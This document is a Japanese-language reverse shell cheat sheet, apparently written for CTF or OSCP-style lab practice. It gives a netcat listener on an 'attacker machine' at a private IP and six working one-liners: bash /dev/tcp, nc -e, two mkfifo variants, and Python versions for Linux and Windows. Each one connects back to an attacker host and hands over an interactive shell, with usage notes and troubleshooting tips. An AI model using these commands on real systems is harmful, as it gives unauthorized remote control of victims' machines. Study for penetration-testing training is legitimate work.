## 受信側（攻撃者マシン 192.168.128.175:4444）で待ち受け
```bash
nc -lvnp 4444
```

## 1. bash の /dev/tcp
```bash
bash -i >& /dev/tcp/192.168.128.175/4444 0>&1
```
- **使う状況**: 標的に bash があれば nc すら不要。最も汎用的な第一候補。
- **注意**: `sh` / `dash` では /dev/tcp が使えない。

## 2. nc -e
```bash
nc 192.168.128.175 -e /bin/bash
```
- **使う状況**: 標的の nc が -e に対応している（古い netcat / ncat）ときの最短手。
- **注意**: 最近の netcat-openbsd では -e が無効化されており使えないことが多い。

## 3. 名前付きパイプ（mkfifo）& nc
```bash
mkfifo /tmp/p; nc 192.168.128.175 4444 < /tmp/p | /bin/bash -i > /tmp/p 2>&1
```
- **使う状況**: nc はあるが -e が使えない環境での定番回避策（CTF/OSCP頻出）。

## 4. 名前付きパイプ（mkfifo）& bash
```bash
mkfifo /tmp/p; exec 3<>/dev/tcp/192.168.128.175/4444; cat <&3 >/tmp/p & bash -i </tmp/p >&3 2>&3
```
- **使う状況**: nc が無く、#1 が使えない/学習目的で #3 の nc 部分を bash の /dev/tcp に置き換えたいとき。
- **仕組み**: `exec 3<>/dev/tcp/...` で読み書き両用のソケット fd 3 を開く → `cat <&3 >/tmp/p` で受信データを FIFO に流し bash の入力に、bash の出力は `>&3` でソケットへ返す。
- **注意**: bash の fd は読み書き両用なので、本来は #1（`bash -i >& /dev/tcp/... 0>&1`）だけで足りる。#4 は #3 との対比で FIFO 構成を理解するための版。

## 5. python(linux)だけが存在する場合。python2でも3でも同じ
```bash
python -c "import socket,subprocess;s=socket.socket();s.connect(('192.168.128.175',4444));subprocess.call(['/bin/sh','-i'],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())"
```
- **使う状況**: #6 と中身は同じ。インタプリタが python2 になるだけ。

## 6. python(win)だけが存在する場合。python2でも3でも同じ
```bash
python -c "import socket,subprocess,threading;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('172.21.31.88',4444));p=subprocess.Popen(['cmd.exe'],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.STDOUT);threading.Thread(target=lambda:[(p.stdin.write(s.recv(1024)),p.stdin.flush()) for _ in iter(int,1)]).start();threading.Thread(target=lambda:[s.send(p.stdout.read(1)) for _ in iter(int,1)]).start()"
```
- **使う状況**: Windows。ソケットの fd を stdio に直接差し替えられないため、`cmd.exe` を Popen し送受信をスレッドで中継する。
- **重要**: 受信データを cmd に渡した直後に `p.stdin.flush()` が必要。無いとコマンドがバッファに溜まり cmd が実行しない（接続はできるが dir 等が無反応になる）。
- **注意**: 接続先は Kali の実IP（`ip -4 addr show eth0` で確認、WSL再起動で変わる）。python2/3 でコードは同じ。

## Tag
reverse,リバース,shell
